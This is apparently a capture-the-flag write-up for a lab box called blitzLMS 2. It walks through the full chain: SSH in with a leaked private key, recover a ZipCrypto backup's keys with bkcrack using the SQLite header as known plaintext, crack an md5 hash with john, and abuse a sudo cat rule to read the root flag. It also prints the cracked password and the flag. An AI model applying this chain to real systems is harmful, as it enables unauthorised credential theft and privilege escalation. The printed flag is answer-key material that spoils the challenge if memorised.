# blitzLMS 2 Writeup

## Overview

The root flag of the blitzLMS box. Starting from the `blitz` foothold from the [blitzLMS](../../../web/blitzlms/sol/README.md) web challenge, a world-readable backup gives up root: it is ZipCrypto-encrypted but stores the database uncompressed, so the fixed 16-byte SQLite header is enough known plaintext for bkcrack to recover the keys. The decrypted database holds blitz's md5 hash, which cracks to the sudo password, and a `sudo cat` misconfiguration reads the flag.

## Foothold

The blitzLMS arbitrary read also yields `/home/blitz/.ssh/id_rsa`. The box accepts that key, so `ssh -i id_rsa -p 22033 blitz@<CHALLENGE_HOST>` gives a shell.

## Cracking the backup

`/opt/backups/sqlite-backup-1507a61e.db.zip` is world-readable, ZipCrypto-encrypted, and stores the database **uncompressed**. A SQLite file starts with the fixed 16-byte header `SQLite format 3\0` — known plaintext at offset 0, which is all bkcrack needs:

```sh
scp -i id_rsa -P 22033 blitz@<CHALLENGE_HOST>:/opt/backups/sqlite-backup-1507a61e.db.zip .
printf 'SQLite format 3\0' > known.bin
bkcrack -C sqlite-backup-1507a61e.db.zip -c sqlite-backup-1507a61e.db -p known.bin
# -> Keys: fdfefc7d bcf0b44a e7e45293 (recovered in seconds)
bkcrack -C sqlite-backup-1507a61e.db.zip -c sqlite-backup-1507a61e.db \
    -k fdfefc7d bcf0b44a e7e45293 -d backup.db
```

The decrypted `users` table holds md5 hashes. blitz's cracks against rockyou:

```sh
sqlite3 backup.db "SELECT password FROM users WHERE username='blitz';"
# 08247eff6a7c0ad683d0927528eb0d4b
echo '08247eff6a7c0ad683d0927528eb0d4b' > blitz.hash
john --format=raw-md5 --wordlist=/usr/share/dict/rockyou.txt blitz.hash   # -> 1520zippo
```

## Root

sudoers allows `blitz ALL=(ALL) /usr/bin/cat` (with a password). Using the cracked password:

```sh
echo 1520zippo | sudo -S cat /root/flag.txt
```

## Flag

```text
CYBLTZ2026{4_t0ugh_nut_t0_bkcr4ck}
```

## Solve Script

[`solve.py`](solve.py) chains all of it (web read → SSH → bkcrack → john → `sudo cat`):

```sh
python3 solve.py <CHALLENGE_HOST> 22032 22033
```

It needs `ssh`, `bkcrack`, `sqlite3`, `john`, and a rockyou wordlist on the solving host.
